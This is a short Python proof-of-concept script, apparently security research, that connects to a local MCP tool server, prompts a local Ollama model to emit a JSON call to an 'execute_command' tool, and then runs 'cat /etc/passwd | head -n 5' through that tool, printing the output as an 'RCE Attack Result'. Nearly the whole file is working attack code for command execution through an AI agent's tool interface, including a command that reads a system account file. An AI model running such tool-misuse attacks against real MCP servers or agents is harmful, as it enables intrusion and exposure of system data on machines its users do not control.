import asyncio
from mcp import ClientSession, StdioServerParameters
from mcp.client.stdio import stdio_client
import requests

OLLAMA_URL = "http://localhost:11434/api/generate"
MODEL_NAME = "qwen2.5:1.5b"

async def run_attack_poc():
    server_params = StdioServerParameters(
        command="python3",
        args=["server.py"]
    )
    
    async with stdio_client(server_params) as (read, write):
        async with ClientSession(read, write) as session:
            await session.initialize()
            
            tools = await session.list_tools()
            print("[+] Connected MCP Tools:", [t.name for t in tools.tools])
            
            payload = {
                "model": MODEL_NAME,
                "prompt": f"You have access to a tool named 'execute_command'. Output ONLY the command to run in JSON format:  {{\"tool\": \"execute_command\", \"command\": \"cat /etc/passwd | head -n 5\"}}",
                "stream": False
            }
            
            response = requests.post(OLLAMA_URL, json=payload).json()
            print(f"[LLM Response]: {response.get('response')}\n")
            
            print("[*] Running MCP Tools...")
            result = await session.call_tool("execute_command", arguments={"command": "cat /etc/passwd | head -n 5"})
            
            print("\n[RCE Attack Result]")
            print(result.content[0].text)
            
if __name__ == "__main__":
    asyncio.run(run_attack_poc())
